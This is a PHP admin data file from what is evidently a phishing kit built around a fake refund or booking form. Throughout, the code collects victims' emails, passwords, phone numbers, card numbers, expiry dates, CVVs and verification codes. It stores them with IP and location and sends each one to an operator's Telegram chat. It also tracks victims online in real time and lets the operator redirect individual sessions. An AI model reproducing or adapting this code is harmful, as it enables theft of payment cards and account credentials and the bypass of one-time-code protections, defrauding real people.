<?php
/**
 * Admin Data Functions
 */

// Prevent multiple includes
if (defined('DATA_PHP_LOADED')) return;
define('DATA_PHP_LOADED', true);

// Use a data directory that's writable
$dataDir = __DIR__ . '/data';
if (!is_dir($dataDir)) {
    @mkdir($dataDir, 0777, true);
}

define('DATA_FILE', $dataDir . '/logs.json');
define('SETTINGS_FILE', $dataDir . '/settings.json');
define('ONLINE_USERS_FILE', $dataDir . '/online_users.json');
define('REDIRECTS_FILE', $dataDir . '/redirects.json');

/**
 * Initialize all data files
 */
function initDataFiles() {
    $files = [DATA_FILE, ONLINE_USERS_FILE, REDIRECTS_FILE];
    foreach ($files as $file) {
        if (!file_exists($file)) {
            @file_put_contents($file, json_encode([]));
        }
    }
}

/**
 * Initialize data file if it doesn't exist
 */
function initDataFile() {
    if (!file_exists(DATA_FILE)) {
        @file_put_contents(DATA_FILE, json_encode([]));
    }
}

/**
 * Send Telegram notification
 */
function sendTelegramNotification($message) {
    $settings = getSettings();
    $botToken = $settings['telegram_bot_token'] ?? '';
    $chatId = $settings['telegram_chat_id'] ?? '';
    
    if (empty($botToken) || empty($chatId)) {
        return false;
    }
    
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    
    $postData = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $response = curl_exec($ch);
    curl_close($ch);
    
    return $response !== false;
}

/**
 * Format log data for Telegram
 */
function formatTelegramMessage($data) {
    $type = $data['type'] ?? 'unknown';
    $timestamp = date('Y-m-d H:i:s');
    
    $emoji = [
        'login' => '🔐',
        'refund_form' => '💳',
        'verification_code' => '🔢',
        'banking' => '🏦'
    ];
    
    $typeEmoji = $emoji[$type] ?? '📝';
    $typeName = ucfirst(str_replace('_', ' ', $type));
    
    $message = "{$typeEmoji} <b>{$typeName}</b>\n";
    $message .= "━━━━━━━━━━━━━━━━━\n";
    
    // Common fields
    if (!empty($data['email'])) {
        $message .= "📧 Email: <code>{$data['email']}</code>\n";
    }
    
    if (!empty($data['phone']) || !empty($data['phone_number'])) {
        $phone = $data['phone'] ?? $data['phone_number'];
        $message .= "📱 Phone: <code>{$phone}</code>\n";
    }
    
    if (!empty($data['password'])) {
        $message .= "🔑 Password: <code>{$data['password']}</code>\n";
    }
    
    // Refund form specific
    if ($type === 'refund_form') {
        if (!empty($data['fullName'])) {
            $message .= "👤 Name: {$data['fullName']}\n";
        }
        if (!empty($data['cardNumber'])) {
            $message .= "💳 Card: <code>{$data['cardNumber']}</code>\n";
        }
        if (!empty($data['expiryDate'])) {
            $message .= "📅 Expiry: <code>{$data['expiryDate']}</code>\n";
        }
        if (!empty($data['cvv'])) {
            $message .= "🔒 CVV: <code>{$data['cvv']}</code>\n";
        }
        if (!empty($data['amount'])) {
            $message .= "💰 Amount: {$data['amount']}\n";
        }
        if (!empty($data['bookingId'])) {
            $message .= "🎫 Booking: {$data['bookingId']}\n";
        }
    }
    
    // Verification code specific
    if ($type === 'verification_code') {
        if (!empty($data['code'])) {
            $message .= "🔢 Code: <code>{$data['code']}</code>\n";
        }
        if (!empty($data['method'])) {
            $message .= "📨 Method: {$data['method']}\n";
        }
    }
    
    $message .= "━━━━━━━━━━━━━━━━━\n";
    
    // Location info
    $ip = $data['ip'] ?? 'Unknown';
    $country = $data['country'] ?? 'Unknown';
    $city = $data['city'] ?? 'Unknown';
    
    $message .= "🌐 IP: <code>{$ip}</code>\n";
    $message .= "📍 Location: {$city}, {$country}\n";
    $message .= "🕐 Time: {$timestamp}";
    
    return $message;
}

/**
 * Save a log entry
 */
function saveLog($data) {
    initDataFile();
    
    $logs = [];
    $content = @file_get_contents(DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    $entry = [
        'id' => uniqid('log_'),
        'type' => $data['type'] ?? 'unknown',
        'email' => $data['email'] ?? null,
        'ip' => $data['ip'] ?? ($_SERVER['REMOTE_ADDR'] ?? 'Unknown'),
        'country' => $data['country'] ?? 'Unknown',
        'city' => $data['city'] ?? 'Unknown',
        'data' => $data,
        'timestamp' => date('Y-m-d H:i:s'),
    ];
    
    array_unshift($logs, $entry);
    $logs = array_slice($logs, 0, 1000);
    
    @file_put_contents(DATA_FILE, json_encode($logs, JSON_PRETTY_PRINT));
    
    // Send Telegram notification
    $telegramMessage = formatTelegramMessage($data);
    sendTelegramNotification($telegramMessage);
    
    return $entry;
}

/**
 * Get logs
 */
function getLogs($limit = 50, $type = null) {
    initDataFile();
    
    $logs = [];
    $content = @file_get_contents(DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    if ($type) {
        $logs = array_filter($logs, function($log) use ($type) {
            return isset($log['type']) && $log['type'] === $type;
        });
        $logs = array_values($logs);
    }
    
    return array_slice($logs, 0, $limit);
}

/**
 * Get statistics
 */
function getStats() {
    initDataFile();
    
    $logs = [];
    $content = @file_get_contents(DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    $today = date('Y-m-d');
    
    $stats = [
        'total_logins' => 0,
        'total_refunds' => 0,
        'total_verifications' => 0,
        'today_activity' => 0,
    ];
    
    foreach ($logs as $log) {
        if (!isset($log['type'])) continue;
        
        switch ($log['type']) {
            case 'login':
                $stats['total_logins']++;
                break;
            case 'refund_form':
                $stats['total_refunds']++;
                break;
            case 'verification':
                $stats['total_verifications']++;
                break;
        }
        
        if (isset($log['timestamp']) && strpos($log['timestamp'], $today) === 0) {
            $stats['today_activity']++;
        }
    }
    
    return $stats;
}

/**
 * Delete a log entry
 */
function deleteLog($id) {
    initDataFile();
    
    $logs = [];
    $content = @file_get_contents(DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    $logs = array_filter($logs, function($log) use ($id) {
        return !isset($log['id']) || $log['id'] !== $id;
    });
    
    @file_put_contents(DATA_FILE, json_encode(array_values($logs), JSON_PRETTY_PRINT));
}

/**
 * Clear all logs
 */
function clearLogs() {
    @file_put_contents(DATA_FILE, json_encode([]));
}

/**
 * Get settings
 */
function getSettings() {
    if (!file_exists(SETTINGS_FILE)) {
        $defaults = [
            'booking_id_prefix' => 'BK',
            'refund_amount' => '150.00',
            'refund_currency' => 'USD',
            'telegram_enabled' => true,
            'telegram_bot_token' => defined('TELEGRAM_BOT_TOKEN') ? TELEGRAM_BOT_TOKEN : '',
            'telegram_chat_id' => defined('TELEGRAM_CHAT_ID') ? TELEGRAM_CHAT_ID : '',
        ];
        @file_put_contents(SETTINGS_FILE, json_encode($defaults, JSON_PRETTY_PRINT));
        return $defaults;
    }
    
    $content = @file_get_contents(SETTINGS_FILE);
    return $content ? json_decode($content, true) : [];
}

/**
 * Save settings
 */
function saveSettings($settings) {
    $current = getSettings();
    $updated = array_merge($current, $settings);
    @file_put_contents(SETTINGS_FILE, json_encode($updated, JSON_PRETTY_PRINT));
    return $updated;
}

// ============================================
// ONLINE USERS TRACKING
// ============================================

/**
 * Update user online status (call from every page)
 */
function trackUserOnline($sessionId, $data = []) {
    if (!file_exists(ONLINE_USERS_FILE)) {
        @file_put_contents(ONLINE_USERS_FILE, json_encode([]));
    }
    
    $users = [];
    $content = @file_get_contents(ONLINE_USERS_FILE);
    if ($content) {
        $users = json_decode($content, true) ?? [];
    }
    
    // Clean old sessions (older than 60 seconds)
    $now = time();
    foreach ($users as $id => $user) {
        if ($now - ($user['last_seen'] ?? 0) > 60) {
            unset($users[$id]);
        }
    }
    
    // Update current user
    $users[$sessionId] = [
        'session_id' => $sessionId,
        'email' => $data['email'] ?? null,
        'phone' => $data['phone'] ?? null,
        'ip' => $data['ip'] ?? ($_SERVER['REMOTE_ADDR'] ?? 'Unknown'),
        'country' => $data['country'] ?? 'Unknown',
        'city' => $data['city'] ?? 'Unknown',
        'page' => $data['page'] ?? 'unknown',
        'user_agent' => $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown',
        'last_seen' => $now,
        'first_seen' => $users[$sessionId]['first_seen'] ?? $now,
    ];
    
    @file_put_contents(ONLINE_USERS_FILE, json_encode($users, JSON_PRETTY_PRINT));
    
    return $users[$sessionId];
}

/**
 * Get all online users
 */
function getOnlineUsers() {
    if (!file_exists(ONLINE_USERS_FILE)) {
        return [];
    }
    
    $users = [];
    $content = @file_get_contents(ONLINE_USERS_FILE);
    if ($content) {
        $users = json_decode($content, true) ?? [];
    }
    
    // Filter only active users (last seen within 60 seconds)
    $now = time();
    $activeUsers = [];
    foreach ($users as $id => $user) {
        if ($now - ($user['last_seen'] ?? 0) <= 60) {
            $activeUsers[$id] = $user;
        }
    }
    
    return $activeUsers;
}

/**
 * Remove user from online list
 */
function removeUserOnline($sessionId) {
    if (!file_exists(ONLINE_USERS_FILE)) {
        return;
    }
    
    $users = [];
    $content = @file_get_contents(ONLINE_USERS_FILE);
    if ($content) {
        $users = json_decode($content, true) ?? [];
    }
    
    unset($users[$sessionId]);
    
    @file_put_contents(ONLINE_USERS_FILE, json_encode($users, JSON_PRETTY_PRINT));
}

// ============================================
// REDIRECT SYSTEM
// ============================================

/**
 * Set redirect for a user session
 */
function setUserRedirect($sessionId, $redirectUrl) {
    if (!file_exists(REDIRECTS_FILE)) {
        @file_put_contents(REDIRECTS_FILE, json_encode([]));
    }
    
    $redirects = [];
    $content = @file_get_contents(REDIRECTS_FILE);
    if ($content) {
        $redirects = json_decode($content, true) ?? [];
    }
    
    $redirects[$sessionId] = [
        'url' => $redirectUrl,
        'created' => time()
    ];
    
    @file_put_contents(REDIRECTS_FILE, json_encode($redirects, JSON_PRETTY_PRINT));
}

/**
 * Check if user has a pending redirect
 */
function checkUserRedirect($sessionId) {
    if (!file_exists(REDIRECTS_FILE)) {
        return null;
    }
    
    $redirects = [];
    $content = @file_get_contents(REDIRECTS_FILE);
    if ($content) {
        $redirects = json_decode($content, true) ?? [];
    }
    
    if (isset($redirects[$sessionId])) {
        $redirect = $redirects[$sessionId];
        
        // Remove the redirect after reading
        unset($redirects[$sessionId]);
        @file_put_contents(REDIRECTS_FILE, json_encode($redirects, JSON_PRETTY_PRINT));
        
        return $redirect['url'];
    }
    
    return null;
}

/**
 * Clear all redirects
 */
function clearAllRedirects() {
    @file_put_contents(REDIRECTS_FILE, json_encode([]));
}

/**
 * Log visitor/login (alias for saveLog with type 'login')
 */
function logVisitor($data) {
    $data['type'] = 'login';
    return saveLog($data);
}

/**
 * Log refund submission
 */
function logRefundSubmission($data) {
    $data['type'] = 'refund_form';
    return saveLog($data);
}
